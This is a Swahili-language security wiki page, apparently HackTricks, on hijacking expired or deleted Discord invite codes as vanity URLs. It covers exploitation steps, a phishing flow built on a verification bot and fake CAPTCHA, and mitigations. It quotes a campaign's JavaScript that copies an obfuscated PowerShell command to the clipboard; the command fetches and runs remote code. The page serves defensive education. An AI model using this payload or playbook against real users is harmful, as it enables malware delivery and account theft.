# <span class="translation-source-anchor" id="discord-invite-hijacking"></span>Utekaji wa Mialiko ya Discord

{{#include ../../banners/hacktricks-training.md}}

Utekaji wa mialiko ya Discord hutumia vibaya kanuni za matumizi upya za viungo maalum vya vanity: msimbo wa muda wa mwaliko uliokwisha muda wake, au msimbo wa kudumu uliofutwa unaojumuisha herufi ndogo na tarakimu pekee, unaweza kusajiliwa kama kiungo cha vanity kwenye seva iliyoimarishwa hadi Kiwango cha 3. Kiungo maalum cha vanity kinaweza pia kupatikana seva yake ya awali inapopoteza Boost ya Kiwango cha 3; kwa mwaliko wa muda wenye herufi kubwa, mshambulizi anaweza kusajili mapema umbo la vanity lenye herufi ndogo huku mwaliko wa kawaida ukiwa bado unatumika, lakini uelekezaji upya huanza tu baada ya mwaliko huo kuisha muda wake.<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="invite-types-and-hijack-risk"></span>Aina za Mialiko na Hatari ya Utekaji

Hatari iliyoonekana hutofautiana kulingana na aina ya mwaliko:<sup>[[1]](#references)[[2]](#references)</sup>

| Aina ya Mwaliko           | Unaweza Kutekwa? | Sharti / Maoni                                                                                       |
|-----------------------|-------------|------------------------------------------------------------------------------------------------------------|
| Kiungo cha Mwaliko wa Muda | ✅          | Baada ya muda wake kuisha, msimbo huo hupatikana na unaweza kusajiliwa upya kama URL ya vanity na seva iliyoimarishwa. |
| Kiungo cha Mwaliko wa Kudumu | ⚠️          | Ukifutwa na ukiwa na herufi ndogo na tarakimu pekee, msimbo huo unaweza kupatikana tena.        |
| Kiungo Maalum cha Vanity    | ✅          | Seva ya awali ikipoteza Boost yake ya Kiwango cha 3, mwaliko wake wa vanity hupatikana kwa ajili ya usajili mpya.    |

## <span class="translation-source-anchor" id="exploitation-steps"></span>Hatua za Kutumia Udhaifu

1. Upelelezi
   - Fuatilia vyanzo vya umma (majukwaa, mitandao ya kijamii, chaneli za Telegram) ili kupata viungo vya mialiko vinavyolingana na muundo wa `discord.gg/{code}` au `discord.com/invite/{code}`.<sup>[[1]](#references)</sup>
   - Kusanya misimbo ya mialiko inayokuvutia (ya muda au vanity).<sup>[[1]](#references)</sup>
2. Usajili wa Mapema
   - Unda au tumia seva iliyopo ya Discord yenye haki za Boost ya Kiwango cha 3.<sup>[[1]](#references)[[2]](#references)</sup>
   - Katika **Mipangilio ya Seva → URL ya Vanity**, jaribu kuweka msimbo wa mwaliko unaolengwa. Ukikubaliwa, msimbo huo huhifadhiwa na seva hasidi.<sup>[[1]](#references)</sup>
3. Kuwasha Utekaji
   - Kwa mialiko ya muda, subiri hadi mwaliko wa awali uishe muda wake (au ufute mwenyewe ikiwa unadhibiti chanzo).<sup>[[1]](#references)</sup>
   - Kwa misimbo yenye herufi kubwa, toleo la herufi ndogo linaweza kudaiwa mara moja, ingawa uelekezaji upya huanza tu baada ya muda wake kuisha.<sup>[[1]](#references)</sup>
4. Uelekezaji Upya wa Kimya
   - Watumiaji wanaotembelea kiungo cha zamani hutumwa bila usumbufu kwenye seva inayodhibitiwa na mshambuliaji mara utekaji nyara unapowezeshwa.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="phishing-flow-via-discord-server"></span>Mtiririko wa Ulaghai wa Kuhadaa kupitia Seva ya Discord

1. Zuia vituo vya seva ili **#verify** pekee ionekane.<sup>[[1]](#references)</sup>
2. Sakinisha roboti (kwa mfano, **Safeguard#0786**) ili kuwaomba wageni wajithibitishe kupitia OAuth2.<sup>[[1]](#references)</sup>
3. Roboti huwaelekeza watumiaji kwenye tovuti ya ulaghai (kwa mfano, `captchaguard.me`) kwa kisingizio cha CAPTCHA au hatua ya uthibitishaji.<sup>[[1]](#references)</sup>
4. Tekeleza ujanja wa UX wa **ClickFix** :<sup>[[1]](#references)</sup>
   - Onyesha ujumbe wa CAPTCHA iliyoharibika.
   - Waelekeze watumiaji kufungua kisanduku cha mazungumzo cha **Win+R** , kubandika amri ya PowerShell iliyopakiwa awali, kisha kubonyeza Enter.

### <span class="translation-source-anchor" id="clickfix-clipboard-injection-example"></span>Mfano wa Kudunga Maudhui kwenye Ubao wa Kunakili wa ClickFix

Kampeni ilitumia JavaScript kunakili amri hasidi ya PowerShell kwenye ubao wa kunakili:<sup>[[1]](#references)</sup>

```javascript
// Copy malicious PowerShell command to clipboard
const cmd = `powershell -NoExit -Command "$r='NJjeywEMXp3L3Fmcv02bj5ibpJWZ0NXYw9yL6MHc0RHa';` +
            `$u=($r[-1..-($r.Length)]-join '');` +
            `$url=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($u));` +
            `iex (iwr -Uri $url)"`;
navigator.clipboard.writeText(cmd);
```

Mbinu hii huepuka upakuaji wa faili moja kwa moja na hutumia vipengele vya kiolesura vinavyozoeleka ili kupunguza mashaka ya watumiaji.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="mitigations"></span>Hatua za Kupunguza Hatari

- Pendelea viungo vya mwaliko vya kudumu na uhakikishe kuwa msimbo una angalau herufi moja kubwa; misimbo ya kudumu iliyofutwa yenye herufi kubwa haiwezi kutumika tena kama viungo maalum.<sup>[[1]](#references)</sup>
- Badilisha misimbo ya mwaliko mara kwa mara na ubatilishe viungo vya zamani.
- Fuatilia hali ya nyongeza za seva ya Discord na madai ya URL maalum.<sup>[[1]](#references)[[2]](#references)</sup>
- Waelimishe watumiaji kuthibitisha uhalisi wa seva na kuepuka kutekeleza amri zilizobandikwa kutoka kwenye ubao wa kunakili.

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Kutoka Imani hadi Tishio: Mialiko ya Discord Iliyotekwa Nyara Yatumika Kusambaza Programu Hasidi kwa Hatua Nyingi](https://research.checkpoint.com/2025/from-trust-to-threat-hijacked-discord-invites-used-for-multi-stage-malware-delivery/)
- [2] [Kiungo Maalum cha Mwaliko – Usaidizi wa Discord](https://support.discord.com/hc/en-us/articles/115001542132-Custom-Invite-Link)

{{#include ../../banners/hacktricks-training.md}}
